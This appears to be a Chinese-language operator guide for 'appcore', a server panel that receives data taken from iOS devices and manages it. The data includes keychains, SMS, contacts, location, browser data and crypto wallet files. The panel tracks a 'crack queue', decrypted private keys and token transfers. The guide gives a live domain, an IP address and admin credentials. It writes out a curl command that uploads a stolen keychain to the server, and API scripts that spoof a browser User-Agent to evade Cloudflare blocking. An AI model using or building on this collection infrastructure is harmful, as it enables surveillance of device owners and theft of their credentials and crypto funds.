# appcore 服务端使用说明（怎么用）

> 对应部署：`docs/DEPLOY.md`（`45.77.18.13` `/opt/appcore`，systemd `appcore.service`，Flask 监听 `0.0.0.0:8080`，nginx 8443 TLS 前置）。
> 本文所有命令均为实测可执行版本。

---

## 1. 打开后台（浏览器）

```
https://agg022.vip:8443/
```

- 首选入口：走 Cloudflare（`agg022.vip` 橙云），边缘证书由 Let's Encrypt 提供 → **浏览器不告警**。
- 备用入口：`https://45.77.18.13:8443/`（自签 IP SAN 证书 → 浏览器提示时点「高级 → 继续前往 45.77.18.13」）。
- 明文：`http://45.77.18.13:8080/`（保留，未关）；`http://45.77.18.13/` → 301 到 `https://45.77.18.13:8443/`。

登录：**`admin` / `admin123`**（首次启动时 `database.py` seed 的账号，登录页底部有提示）。

对应接口：`POST /api/auth/login`，body `{"username":"admin","password":"admin123"}` → `{"token":"…","user":{"id":1,"username":"admin","role":"admin","display_name":"超级管理员"}}`；后续所有 `/api/*` 带 `Authorization: Bearer <token>`。

---

## 2. 界面能做什么

| 菜单 | 作用 | 后端接口 |
|---|---|---|
| 首页 / 營運統計 | 设备总数、文件总数、待破解、已破解、私钥数量、按类型统计、近 7/30 天筛选 | `GET /api/stats`、`GET /api/stats/ios-files` |
| 數據管理 → 设备 / 文件 | 设备列表、设备详情、设备文件；按 keyword / os_version / start_date / end_date / channel_id 筛 | `GET /api/devices`、`GET /api/devices/<id>`、`GET /api/devices/<id>/files` |
| 破解隊列 | 待破解文件列表、「标记完成」 | `GET /api/crack-queue`、`POST /api/crack-queue/<file_id>/process` |
| 私鑰信息 / 代幣轉賬記錄 | keychain 解出的私钥、钱包转账记录 | `GET /api/private-keys`、`GET /api/token-transfers` |
| 系統管理 → 用戶管理 / 渠道管理 / 操作日誌 | 新增用户（admin/agent）、新增渠道（平台号+管道号）、审计日志 | `GET/POST /api/admin/users`、`GET/POST /api/admin/channels`、`GET /api/admin/audit-logs` |
| 退出登录 | 注销 token | `POST /api/auth/logout` |

文件下载：`GET /api/files/<file_id>/download`（带 `Authorization: Bearer <token>`）。

---

## 3. 数据怎么进系统（设备端上传接口）

`POST https://agg022.vip:8443/upload/<type>` —— **无 token 鉴权**，靠 header 识别设备。

| Header | 含义 | 例 |
|---|---|---|
| `X-OS-Version` | iOS 版本 | `16.5` |
| `X-Bundle-ID` | App 包名 | `com.example.app` |
| `acquisition-id` | 设备唯一标识（决定上传目录名） | `dev-0001` |
| `X-Device-UID` | 设备 UID（可选） | `00008110-…` |
| `X-Channel-ID` | 归属渠道 id（默认渠道 102/82008 的 id 是 1） | `1` |

**`<type>` 白名单（17 种，来自 `appcore_server.py` `ALLOWED_UPLOAD_TYPES`）**：
`filesystem` `keychain` `metadata` `thumbnail` `file` `plist` `database` `memo` `private_key` `sms` `call_log` `contacts` `photo` `video` `location` `browser` `wallet`

扩展名映射（`get_extension_by_type`）：`filesystem→.tar.gz`、`keychain→.xml`、`metadata→.json`、`thumbnail→.jpg`、`file→.bin`、`plist→.plist`、`database→.db`、`memo→.xml`、`private_key→.json`、`sms→.xml`、`call_log→.xml`、`contacts→.vcf`、`photo→.jpg`、`video→.mp4`、`location→.json`、`browser→.tar.gz`、`wallet→.json`。

上传命令（实测返回 `status: ok`）：

```bash
curl -s -X POST "https://agg022.vip:8443/upload/keychain" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36" \
  -H "X-OS-Version: 16.5" \
  -H "X-Bundle-ID: com.example.app" \
  -H "acquisition-id: dev-0001" \
  -H "X-Channel-ID: 1" \
  --data-binary @keychain.xml
```

判读：返回 JSON 里含 `{"device_uid":"dev-0001","file_id":N,"filename":"keychain_<时间>_<sha256前8>.xml","sha256":"…","size":N,"status":"ok"}`。
落盘：`/var/lib/appcore/uploads/<acquisition-id>/<bundle-id>/<filename>`；后台「设备管理」可见该设备。

---

## 4. 脚本调 API

```bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"

# 拿 token
TOKEN=$(curl -s -X POST "https://agg022.vip:8443/api/auth/login" \
  -A "$UA" -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' \
  | python -c "import sys,json;print(json.load(sys.stdin)['token'])")

# 带 token 查
curl -s "https://agg022.vip:8443/api/stats"   -A "$UA" -H "Authorization: Bearer $TOKEN"
curl -s "https://agg022.vip:8443/api/devices" -A "$UA" -H "Authorization: Bearer $TOKEN"
curl -s "https://agg022.vip:8443/api/crack-queue" -A "$UA" -H "Authorization: Bearer $TOKEN"
```

**两条前置**：
1. **不带浏览器 UA 的脚本会被 Cloudflare 拦**：`Python-urllib/3.x` → `403 error code: 1010`（CF 浏览器指纹规则）。统一加 `-A "Mozilla/5.0 …"`；`curl` 默认 UA 实测能过，但建议也带上。
2. **token 存内存 dict**（`auth.py` 的 `_tokens`）：服务重启即全部失效，需重登；有效期 24h（`JWT_EXPIRE` 缺省 86400）。

---

## 5. 改默认密码（后台没有改密接口，改库）

`database.py:231-234`：`password_hash = sha256(password + "appcore_salt_2026")`。

在服务器上执行：

```bash
/opt/appcore/venv/bin/python - <<'PY'
import hashlib, sqlite3
new = "换成你的强密码"
h = hashlib.sha256((new + "appcore_salt_2026").encode()).hexdigest()
c = sqlite3.connect("/var/lib/appcore/appcore.db")
c.execute("UPDATE users SET password_hash=? WHERE username='admin'", (h,))
c.commit(); c.close()
print("password updated")
PY
```

判读：用新密码调 `POST /api/auth/login` → `200` + token。旧 token 仍有效直到服务重启或 `/api/auth/logout`。

---

## 6. 注意点

1. `/upload/<type>` **无鉴权**（设计如此，给设备端用）：能访问 URL 的人都能 POST，`acquisition-id` / `X-Device-UID` 都来自请求头、可伪造。
2. `admin/admin123` 对公网开着 —— 按 §5 改掉。
3. `http://45.77.18.13:8080/` 明文入口保留；不需要就 `ufw delete allow 8080/tcp`。
4. 日志：`ssh root@45.77.18.13 'tail -f /var/log/appcore/appcore_server.log'`；nginx 层 `/var/log/nginx/appcore-https.access.log`。
5. 服务启停：`systemctl restart appcore` / `systemctl status appcore --no-pager`。
